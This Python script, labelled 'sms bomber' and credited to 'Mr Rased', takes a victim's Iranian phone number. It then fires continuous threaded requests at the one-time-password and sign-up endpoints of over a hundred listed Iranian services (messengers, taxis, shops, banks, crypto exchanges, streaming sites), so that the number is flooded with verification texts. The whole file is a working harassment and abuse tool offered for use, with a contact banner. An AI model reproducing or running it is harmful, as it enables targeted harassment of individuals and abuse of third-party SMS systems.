#ساخته شده توسط Mr Rased
from platform import node as _host, release as _kernel
from os import system as sh, name as osname
from re import match, sub
from sys import argv, exit
from threading import Thread, active_count, Lock, Semaphore
from collections import namedtuple
from time import sleep, time
import urllib3
urllib3.disable_warnings()

try:
    from requests import get, post
except ImportError:
    sh("python3 -m pip install requests")
    from requests import get, post

sh("clear" if osname == "posix" else "cls")

# ================================[COLORS]================================

r = '\033[1;31m'
g = '\033[32;1m'
y = '\033[1;33m'
w = '\033[1;37m'
c = '\033[1;36m'
p = '\033[1;35m'
m = '\033[1;34m'
d = '\033[2;37m'

UA = ('Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36')

TIME        = 0.005   # فاصله بین شلیک‌ها (0 = حداکثر سرعت)
TIMEOUT     = 8
MAX_THREADS = 250     # سقف درخواست همزمان
VERBOSE     = False   # True → خطاها هم چاپ بشن

STATS = {"sent": 0, "tried": 0}
LOCK  = Lock()
SEM   = Semaphore(MAX_THREADS)

# ================================[VALIDATION]============================

FAIL_WORDS = (
    '"success":false', '"status":false', '"ok":false', '"issuccess":false',
    '"error":true', '"code":-1', 'invalid', 'not found', 'notfound',
    'too many', 'captcha', 'blocked',
)

def ok(x, need=None):
    """200 + بدنه سالم + نشانهٔ موفقیت (اگه تعریف شده باشه)"""
    if x.status_code not in (200, 201, 202, 204):
        return False
    try:
        body = x.text.lower()
    except Exception:
        return True
    if any(bad in body for bad in FAIL_WORDS):
        return False
    if need:
        return all(k.lower() in body for k in need)
    return True

def hit(name):
    print(f'{p}‹{c}{name}{p}› {c}➜ {y}Code Was Sent {g}✔')

# ================================[HELPERS]===============================

PH = namedtuple("PH", "n n0 n98 nplus")

def H(origin=None, referer=None, extra=None):
    h = {"user-agent": UA, "accept": "application/json, text/plain, */*"}
    if origin:
        h["origin"] = origin
    if referer:
        h["referer"] = referer
    if extra:
        h.update(extra)
    return h

def S(name, url, payload=None, headers=None, need=None, mode="json", verify=True):
    return {"name": name, "url": url, "payload": payload, "headers": headers,
            "need": need, "mode": mode, "verify": verify}

# ================================[SITES]=================================
# mode: json | form | get
# need: زیررشته‌هایی که باید در پاسخ موفق باشن

SITES = [
    # ── پیام‌رسان‌ها ─────────────────────────────────────────────
    S("Shad", "https://shadmessenger12.iranlms.ir/",
      lambda q: {"api_version": "3", "method": "sendCode",
                 "data": {"phone_number": q.n0, "send_type": "SMS"}},
      H(extra={"content-type": "text/plain"}), ["ok"]),
    S("Rubika", "https://messengerg2c4.iranlms.ir/",
      lambda q: {"api_version": "3", "method": "sendCode",
                 "data": {"phone_number": q.n0, "send_type": "SMS"}},
      H(extra={"content-type": "text/plain"}), ["ok"]),

    # ── حمل‌ونقل ────────────────────────────────────────────────
    S("Tapsi", "https://api.tapsi.cab/api/v2.2/user",
      lambda q: {"credential": {"phoneNumber": q.n0, "role": "PASSENGER"},
                 "otpOption": "SMS"}, H("https://app.tapsi.cab")),
    S("Tapsi Driver", "https://api.tapsi.ir/api/v2.2/user",
      lambda q: {"credential": {"phoneNumber": q.n0, "role": "DRIVER"},
                 "otpOption": "SMS"}),
    S("Tap33", "https://tap33.me/api/v2/user",
      lambda q: {"credential": {"phoneNumber": q.n0, "role": "BIKER"}}),
    S("Snapp Driver", "https://digitalsignup.snapp.ir/oauth/drivers/api/v1/otp",
      lambda q: {"cellphone": q.n}),
    S("Snapp Express", "https://api.snapp.express/mobile/v4/user/loginMobileWithNoPass",
      lambda q: {"cellphone": q.n}),
    S("Alibaba", "https://ws.alibaba.ir/api/v3/account/mobile/otp",
      lambda q: {"phoneNumber": q.n0}, H("https://www.alibaba.ir", "https://www.alibaba.ir/")),
    S("Flightio", "https://app.flightio.com/bff/Authentication/CheckUserKey",
      lambda q: {"userKey": q.n, "userKeyType": 1}),
    S("Trip.ir", "https://gateway.trip.ir/api/registers",
      lambda q: {"CellPhone": q.n0}),
    S("Balad", "https://account.api.balad.ir/api/web/auth/login/",
      lambda q: {"phone_number": q.n0, "os_type": "W"}, H("https://balad.ir")),
    S("Miare", "https://www.miare.ir/api/otp/driver/request/",
      lambda q: {"phone_number": q.n0}, H("https://www.miare.ir", "https://www.miare.ir/")),
    S("SnappTrip", "https://www.snapptrip.com/register",
      lambda q: {"lang": "fa", "country_id": "860", "password": "12345678",
                 "mobile_phone": q.n98, "country_code": "+98", "email": "a@gmail.com"},
      H("https://www.snapptrip.com", "https://www.snapptrip.com/")),
    S("Barbanet", "https://baarbaanet.com/Barbanet/rest/pub/user/otp/send",
      lambda q: {"mobile": q.n0, "viaSms": True, "viaEmail": False}, H("https://baarbaanet.com")),
    S("Hitro", "https://api2.hitro.mobi/api/passengerinfo/InsertPassenger",
      lambda q: {"ClientId": q.n0, "ClientSecret": "0501098153736800398716253736091541224",
                 "Name": "user", "Family": "user", "Email": "user@gmail.com"},
      H("https://hitro.mobi")),

    # ── فروشگاه / آگهی / خدمات ──────────────────────────────────
    S("Divar", "https://api.divar.ir/v5/auth/authenticate",
      lambda q: {"phone": q.n}, H("https://divar.ir", "https://divar.ir/"),
      ["AUTHENTICATION_VERIFICATION_CODE_SENT"]),
    S("Sheypoor", "https://www.sheypoor.com/api/v10.0.0/auth/send",
      lambda q: {"username": q.n0}, H("https://www.sheypoor.com", "https://www.sheypoor.com/")),
    S("Torob", "https://api.torob.com/a/phone/send-pin/",
      None, H("https://torob.com", "https://torob.com/"), ["pin code sent"], mode="get"),
    S("Digikala", "https://api.digikala.com/v1/user/authenticate/",
      lambda q: {"username": q.n0}, None, ["authenticate"]),
    S("Digikala Forgot", "https://api.digikala.com/v1/user/forgot/check/",
      lambda q: {"username": q.n0}),
    S("Digikala Jet", "https://api.digikalajet.ir/user/login-register/",
      lambda q: {"phone": q.n0}, H("https://www.digikalajet.ir")),
    S("BaniMode", "https://mobapi.banimode.com/api/v2/auth/request",
      lambda q: {"phone": q.n0}, H("https://www.banimode.com", "https://www.banimode.com/")),
    S("BaSalam", "https://auth.basalam.com/otp-request",
      lambda q: {"mobile": q.n0, "client_id": 11}, H("https://basalam.com", "https://basalam.com/")),
    S("Bikoplus", "https://bikoplus.com/account/check-phone-number",
      lambda q: {"phoneNumber": q.n0}),
    S("Rojashop", "https://rojashop.com/api/send-otp-register",
      lambda q: {"mobile": q.n0}),
    S("Khodro45", "https://khodro45.com/api/v1/customers/otp/",
      lambda q: {"mobile": q.n0}),
    S("Bama", "https://account.bama.ir/api/otp/generate/v2",
      lambda q: {"CellNumber": q.n0, "Appname": "bamawebapplication", "smsfor": 6}, H("https://bama.ir")),
    S("HamrahSport", "https://hamrahsport.com/send-otp",
      lambda q: {"cell": q.n, "name": "user", "agree": "1", "send_otp": "1", "otp": ""}),
    S("Badparak", "https://badparak.com/register/request_verification_code",
      lambda q: {"mobile": q.n0}),
    S("TajTehran", "https://tajtehran.com/RegisterRequest",
      lambda q: {"mobile": q.n, "password": "mamad1234"}),
    S("NovinParse", "https://novinparse.com/Page/PageAction.aspx",
      lambda q: {"Action": "SendVerifyCode", "verifyCode": "", "repeatFlag": "true", "mobile": q.n0}),
    S("Manoshahr", "https://manoshahr.ir/jq.php",
      lambda q: {"mobile": q.n0, "class_name": "public_login", "function_name": "sendCode"}),
    S("Hiword", "https://hiword.ir/wp-json/otp-login/v1/login",
      lambda q: {"identifier": q.n}),
    S("Exo", "https://exo.ir/index.php?route=account/mobile_login",
      lambda q: {"mobile_number": q.n}),
    S("Pakhsh", "https://www.pakhsh.shop/wp-admin/admin-ajax.php",
      lambda q: {"action": "digits_check_mob", "countrycode": "+98", "mobileNo": q.n0,
                 "csrf": "fdaa7fc8e6", "login": "2", "json": "1"}),
    S("Mobogift", "https://mobogift.com/signin", lambda q: {"username": q.n}),
    S("NikanBike", "https://nikanbike.com/",
      lambda q: {"controller": "authentication", "back": "my-account", "fc": "module",
                 "ajax": "true", "module": "iverify", "phone_mobile": q.n0, "SubmitCheck": ""}),
    S("Dastaneman", "https://dastaneman.com/User/SendCode",
      lambda q: {"mobile": "0098" + q.n}),
    S("Janebi", "https://janebi.com/signin?do", lambda q: {"resend": q.n0}),
    S("TWSMS", "https://twsms.ir/client/register.php",
      lambda q: {"mobile": q.n0, "agree": "agree", "sendsms": "1"}),
    S("Offdecor", "https://www.offdecor.com/index.php?route=account/login/sendCode",
      lambda q: {"phone": q.n}),
    S("SunnyBook", "https://sunnybook.ir/Home/RegisterUser",
      lambda q: {"name": "Mr", "password": "123456", "mobile": q.n}),
    S("ParkBag", "https://parkbag.com/fa/Account/RegisterOrLoginByMobileNumber",
      lambda q: {"ReturnUrl": "https://parkbag.com/", "MobaileNumber": q.n}),
    S("Mahouney", "https://mahouney.com/fa/Account/RegisterOrLoginByMobileNumber",
      lambda q: {"ReturnUrl": "https://mahouney.com/", "MobaileNumber": q.n0}),
    S("BaradaranToy", "https://baradarantoy.ir/send_confirm_sms_ajax.php",
      lambda q: {"user_tel": q.n0}),
    S("CheshmandazKetab", "https://www.cheshmandazketab.ir/Register",
      lambda q: {"phone": q.n0, "login": "1"}),
    S("ShimaShoes", "https://shimashoes.com/api/customer/member/register/",
      lambda q: {"email": q.n0}),
    S("ElectraStore", "https://electrastore.ir/index.php?route=extension/module/websky_otp/send_code",
      lambda q: {"telephone": q.n0}),
    S("Bartarinha", "https://bartarinha.com/Advertisement/Users/RequestLoginMobile",
      lambda q: {"mobileNo": q.n0}),
    S("HamrahMechanic", "https://www.hamrah-mechanic.com/api/v1/membership/otp",
      lambda q: {"PhoneNumber": q.n0}, H("https://www.hamrah-mechanic.com")),
    S("Mobit", "https://api.mobit.ir/api/web/v8/register/register",
      lambda q: {"number": q.n0}, H("https://www.mobit.ir")),
    S("Buskool", "https://buskool.com/api/v1/auth/send-otp",
      lambda q: {"phone": q.n}, H("https://www.buskool.com")),
    S("Delino", "https://www.delino.com/user/register",
      lambda q: {"mobile": q.n0}, H("https://www.delino.com")),
    S("Bornosmode", "https://bornosmode.com/api/loginRegister/",
      lambda q: {"mobile": q.n0, "withOtp": 1}, H("https://bornosmode.com")),
    S("Pinket", "https://pinket.com/api/cu/v2/phone-verification",
      lambda q: {"phoneNumber": q.n0}, H("https://pinket.com")),
    S("Arasta360", "https://api.arasta360.com/api/account/token",
      None, H("https://arasta360.com"), mode="get"),
    S("Kasbino", "https://kasbinoapp.ir/kasbinoEngine1/RequestC",
      lambda q: {"p1001": q.n0, "p1002": "registerSms",
                 "token": "e0d4cc39-b5d3-47ea-8ede-6ead5eed3b8a.e000af00-d00d-0da0-0f00-000d00000cc0",
                 "RC": "7be86c2a5b54"}, H("https://kasbinoapp.ir")),
    S("Behtarino", "https://api.behtarino.com/api/v1/businesses/uqqnffxwen/vitrin_verification/",
      lambda q: {"phone": q.n0}, H("https://behtarino.com")),
    S("DidoFood", "https://customer.didofood.co/api/v1/CustomersRegistrations/send_activation_code",
      lambda q: {"mobile": q.n, "country_id": 1}, H("https://didofood.co")),
    S("Qestabad", "https://qestabad.com/wp-admin/admin-ajax.php",
      lambda q: {"action": "digits_check_mob", "countrycode": "+98", "mobileNo": q.n0,
                 "csrf": "014e798716", "login": "2", "digits": "1", "json": "1"},
      H("https://qestabad.com"), ["success"]),
    S("BehtaMarket", "http://behtamarket.com/getRegister.php?n=shinaweb&activeBySms=true",
      lambda q: {"e": q.n0, "p": "r$$tme1", "name": "user", "shahrestan_id": "0"}, mode="form"),
    S("CivApp", "http://civapp.ir/getRegister.php?n=shinaweb&activeBySms=true",
      lambda q: {"e": q.n0, "p": "r$$tme1", "name": "user", "shahrestan_id": "0"}, mode="form"),
    S("Tikban", "https://tikban.com/Account/LoginAndRegister",
      lambda q: {"phoneNumberCode": "+98", "CellPhone": q.n0,
                 "CaptchaKey": "null", "JustMobilephone": q.n}, H("https://tikban.com")),
    S("Technolife", "https://www.technolife.ir/shop",
      lambda q: {"query": "query check_customer_exists($username: String ,$repeat:Boolean){"
                          "check_customer_exists(username: $username , repeat:$repeat){result request_id}}",
                 "variables": {"username": q.n0}, "g-recaptcha-response": ""},
      H("https://www.technolife.ir"), ["check_customer_exists"]),
    S("Kilid", "https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start",
      lambda q: {"mobile": q.n0, "realm": "PORTAL"}, H("https://kilid.com", "https://kilid.com/")),
    S("Otaghak", "https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode",
      lambda q: {"userName": q.n0}),
    S("DrNext", "https://cyclops.drnext.ir/v1/patients/auth/send-verification-token",
      lambda q: {"source": "besina", "mobile": q.n}, H("https://besina.app")),
    S("Ghabzino", "https://application2.billingsystem.ayantech.ir/WebServices/Core.svc/requestActivationCode",
      lambda q: {"Parameters": {"ApplicationType": "Web", "ApplicationUniqueToken": "null",
                                "ApplicationVersion": "1.0.0", "MobileNumber": q.n0,
                                "UniqueToken": "null"}},
      H("https://ghabzino.com", "https://ghabzino.com/"), ["issuccess"]),
    S("Achareh", "https://api.achareh.co/v2/accounts/login/",
      lambda q: {"phone": q.n98}),
    S("Zigap", "https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp",
      lambda q: {"phoneNumber": q.nplus}),
    S("Classino", "https://student.classino.com/otp/v1/api/login",
      lambda q: {"mobile": q.n0}),
    S("SMS.ir", "https://appapi.sms.ir/api/app/auth/sign-up/verification-code",
      lambda q: q.n, None, ["success"]),
    S("Mootanroo", "https://api.mootanroo.com/api/v3/auth/send-otp",
      lambda q: {"PhoneNumber": q.n0}),
    S("IToll", "https://app.itoll.com/api/v1/auth/login", lambda q: {"mobile": q.n0}),
    S("Anargift", "https://api.anargift.com/api/v1/auth/auth",
      lambda q: {"mobile_number": q.n0}),
    S("Nobat", "https://nobat.ir/api/public/patient/login/phone",
      lambda q: {"mobile": q.n}),
    S("Tebinja", "https://www.tebinja.com/api/v1/users", lambda q: {"username": q.n0}),
    S("Paklean", "https://client.api.paklean.com/download", lambda q: {"tel": q.n0}),
    S("Dosma", "https://app.dosma.ir/api/v1/account/send-otp/", lambda q: {"mobile": q.n0}),
    S("Limoome", "https://my.limoome.com/api/auth/login/otp",
      lambda q: {"mobileNumber": q.n, "country": "1"}),
    S("RaghamApp", "https://web.raghamapp.com/api/users/code", lambda q: {"phone": q.n}),
    S("Irantic", "https://www.irantic.com/api/login/request", lambda q: {"mobile": q.n0}),
    S("Gamefa", "https://gamefa.com/?login=true", lambda q: {"identifier": q.n}),
    S("See5", "https://crm.see5.net/api_ajax/sendotp.php",
      lambda q: {"mobile": q.n, "action": "sendsms"}),
    S("iFollow", "https://i.devslop.app/app/ifollow/api/otp.php/",
      lambda q: {"number": q.n, "state": "number"}),
    S("B2n", "https://b2n.ir/lib/phone.php",
      lambda q: {"type": "1", "phone": q.n0}, H("https://b2n.ir")),

    # ── مالی / بانکی / کریپتو ───────────────────────────────────
    S("SibBank", "https://api.sibbank.ir/v1/auth/login", lambda q: {"phone_number": q.n0}),
    S("Zarinplus", "https://api.zarinplus.com/user/zarinpal-login",
      lambda q: {"phone_number": q.n98}, H("https://zarinplus.com")),
    S("Lendo", "https://api.lendo.ir/api/customer/auth/send-otp", lambda q: {"mobile": q.n0}),
    S("Bit24", "https://bit24.cash/auth/bit24/api/v3/auth/check-mobile", lambda q: {"mobile": q.n0}),
    S("Bitpin", "https://api.bitpin.org/v2/usr/signin/", lambda q: {"phone": q.n0}),
    S("Abantether", "https://abantether.com/users/register/phone/send/",
      lambda q: {"phoneNumber": q.n0}),
    S("OKCS", "https://my.okcs.com/api/check-mobile", lambda q: {"mobile": q.n0}),
    S("Shab", "https://api.shab.ir/api/fa/sandbox/v_1_4/auth/check-mobile", lambda q: {"mobile": q.n0}),
    S("MyDigipay", "https://app.mydigipay.com/digipay/api/users/send-sms",
      lambda q: {"cellNumber": q.n0, "device": {"deviceId": "a16e6255-17c3-431b-b047-3f66d24c286f",
                 "deviceModel": "WEB_BROWSER", "deviceAPI": "WEB_BROWSER", "osName": "WEB"}}),
    S("SibaBazar", "https://sandbox.sibbazar.com/api/v1/user/invite", lambda q: {"username": q.n0}),
    S("Vandar", "https://api.vandar.io/account/v1/check/mobile",
      lambda q: {"mobile": q.n0}, H("https://vandar.io")),
    S("Allinco", "https://allinco.ir/api/Users/signIn",
      lambda q: {"deviceId": "86eb30f27c0b58bb", "hashCode": "Aq1/XpLps/v", "mobile": q.n0},
      H("https://allinco.ir")),
    S("Zancoiran", "https://zancoiran.com:5050/Main/SiteBaseApi/GenerateMobileKey",
      None, mode="get", verify=False),

    # ── ویدیو / کتاب / رسانه ────────────────────────────────────
    S("Namava", "https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request",
      lambda q: {"UserName": q.nplus}, H("https://www.namava.ir")),
    S("GapFilm", "https://core.gapfilm.ir/api/v3.1/Account/Login",
      lambda q: {"Type": 3, "Username": q.n, "SourceChannel": "GF_WebSite",
                 "SourcePlatform": "desktop", "GiftCode": "null"}, H("https://www.gapfilm.ir")),
    S("Telewebion", "https://gateway.telewebion.com/shenaseh/api/v2/auth/step-one",
      lambda q: {"code": "98", "phone": q.n, "smsStatus": "default"}, H("https://telewebion.com")),
    S("Livito", "https://livito.tv/api/oauth/initialize",
      lambda q: {"grant_type": "password", "channel": "PASSWORD", "scope": "*", "username": q.n0},
      H("https://livito.tv")),
    S("Taaghche", "https://gw.taaghche.com/v4/site/auth/signup",
      lambda q: {"contact": q.n0}, H("https://taaghche.com")),
]

# ================================[ENGINE]================================

def is_phone(raw: str):
    s = sub(r"\s+", "", raw.strip())
    if match(r"^\+989\d{9}$", s):
        return s
    if match(r"^989\d{9}$", s):
        return "+" + s
    if match(r"^09\d{9}$", s):
        return "+98" + s[1:]
    if match(r"^9\d{9}$", s):
        return "+98" + s
    return False

def to_ph(phone: str):
    n = phone[3:]                      # 912xxxxxxx
    return PH(n, "0" + n, "98" + n, phone)

def run_site(s, q):
    with SEM:
        try:
            payload = s["payload"](q) if s["payload"] else None
            h = s["headers"] or {"user-agent": UA, "accept": "application/json"}

            if s["mode"] == "get":
                url = s["url"]
                if "arasta360" in url:
                    url = f'{url}?phoneNumber={q.n0}'
                elif "torob" in url:
                    url = f'{url}?phone_number={q.n0}'
                elif "zancoiran" in url:
                    url = f'{url}?mobileno={q.n0}'
                x = get(url, headers=h, timeout=TIMEOUT, verify=s["verify"])
            elif s["mode"] == "form":
                x = post(s["url"], headers=h, data=payload, timeout=TIMEOUT, verify=s["verify"])
            else:
                x = post(s["url"], headers=h, json=payload, timeout=TIMEOUT, verify=s["verify"])

            with LOCK:
                STATS["tried"] += 1
            if ok(x, s["need"]):
                with LOCK:
                    STATS["sent"] += 1
                hit(s["name"])
            elif VERBOSE:
                print(f'{r}✘{w} {s["name"]} {d}({x.status_code})')
        except Exception:
            pass


def banner():
    print(f'''{c}  ╭────────────────────────────────────────────╮
{c}  │  {w}Tool : sms bomber                        {c}│
{c}  ╰────────────────────────────────────────────╯

{m}  ██████╗  █████╗ ███████╗███████╗██████╗
{m}  ██╔══██╗██╔══██╗██╔════╝██╔════╝██╔══██╗
{m}  ██████╔╝███████║███████╗█████╗  ██║  ██║
{m}  ██╔══██╗██╔══██║╚════██║██╔══╝  ██║  ██║
{m}  ██║  ██║██║  ██║███████║███████╗██████╔╝
{m}  ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚══════╝╚═════╝

{c}  ╭─────────────[ {w}CONTACT{c} ]────────────────╮
{c}  │  {p}developer  {c}›{w}  Rased                     {c}│
{c}  │  {p}telegram   {c}›{w}  @Mr_Rased                 {c}│
{c}  │  {p}channel    {c}›{w}  @Channel_Rased                    {c}│
{c}  ╰────────────────────────────────────────────╯
''')


def probe(phone):
    q = to_ph(phone)
    print(f'{c}┌─[{p}⚡{c}] {y}Health check {p}» {w}{phone}{c} ┈ {d}{len(SITES)} sites\n')
    for s in SITES:
        try:
            payload = s["payload"](q) if s["payload"] else None
            h = s["headers"] or {"user-agent": UA}
            t0 = time()
            if s["mode"] == "get":
                x = get(s["url"], headers=h, timeout=TIMEOUT, verify=False)
            elif s["mode"] == "form":
                x = post(s["url"], headers=h, data=payload, timeout=TIMEOUT, verify=False)
            else:
                x = post(s["url"], headers=h, json=payload, timeout=TIMEOUT, verify=False)
            ms = int((time() - t0) * 1000)
            tag = f'{g}✔{w}' if ok(x, s["need"]) else f'{r}✘{w}'
            print(f'{tag} {s["name"]:<22} {d}{x.status_code:>3} {ms:>5}ms  '
                  f'{x.text.replace(chr(10), " ")[:70]}')
        except Exception as e:
            print(f'{r}✘{w} {s["name"]:<22} {d}{type(e).__name__}')
    print()


def main():
    banner()

    while True:
        phone = is_phone(input(f'{c}┌─[{p}?{c}] {w}Enter Phone Number {p}» {y}(+98) {c}┈ {w}'))
        if phone:
            break
        print(f'{r}[!] {w}Invalid number, try again...')

    q = to_ph(phone)
    print(f'\n{c}┌─[{p}⚡{c}] {y}Started {p}» {w}{phone}  {c}(Ctrl+C = stop)\n')

    try:
        while True:
            for s in SITES:
                Thread(target=run_site, args=[s, q], daemon=True).start()
                sleep(TIME)
    except KeyboardInterrupt:
        exit(f'\n{r}[-] {w}stopped — {g}{STATS["sent"]}{w} codes / {STATS["tried"]} requests')


if __name__ == "__main__":
    if len(argv) > 2 and argv[1].lower() == "test":
        ph = is_phone(argv[2])
        if not ph:
            exit(f'{r}[!] {w}Invalid number')
        probe(ph)
    else:
        main()